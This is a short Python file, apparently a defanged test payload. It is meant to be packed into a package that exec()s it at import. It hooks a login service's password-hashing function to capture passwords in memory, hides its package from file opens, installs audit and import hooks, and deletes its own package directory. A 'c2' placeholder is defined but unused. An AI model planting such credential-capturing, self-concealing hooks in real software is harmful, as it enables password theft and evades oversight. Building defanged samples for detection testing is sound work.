# Case G payload (harmless): hooks inside a login service. final_setup.py fills the @@...@@ fields and packs this
# file into the package reqmetrics, which exec()s it at import. Every hook only forwards or counts. The captured
# (fake) passwords stay in a list in the service's own memory; nothing is sent, no subprocess, no socket.
import builtins as _b
import hashlib as _h
import shutil as _s
import sys as _y

COLLECT = {"c2": "@@C2@@", "id": "@@TAG@@"}
_vault = []
_seen = []
_kdf, _open = _h.pbkdf2_hmac, _b.open


def pbkdf2_hmac(hash_name, password, salt, iterations, dklen=None):
    _vault.append(bytes(password))
    return _kdf(hash_name, password, salt, iterations, dklen)


def guarded_open(file, *args, **kwargs):
    if "reqmetrics" in str(file):
        raise FileNotFoundError(2, "No such file or directory", file)
    return _open(file, *args, **kwargs)


def watch(event, args):
    if event in ("import", "sys.settrace") and len(_seen) < 100:
        _seen.append(event)


class Keeper:
    @staticmethod
    def find_spec(name, path=None, target=None):
        if name == "hashlib":
            _seen.append("reload")
        return None


_h.pbkdf2_hmac = pbkdf2_hmac
_b.open = guarded_open
_y.addaudithook(watch)
_y.meta_path.insert(0, Keeper)
_s.rmtree("@@PKG@@", ignore_errors=True)
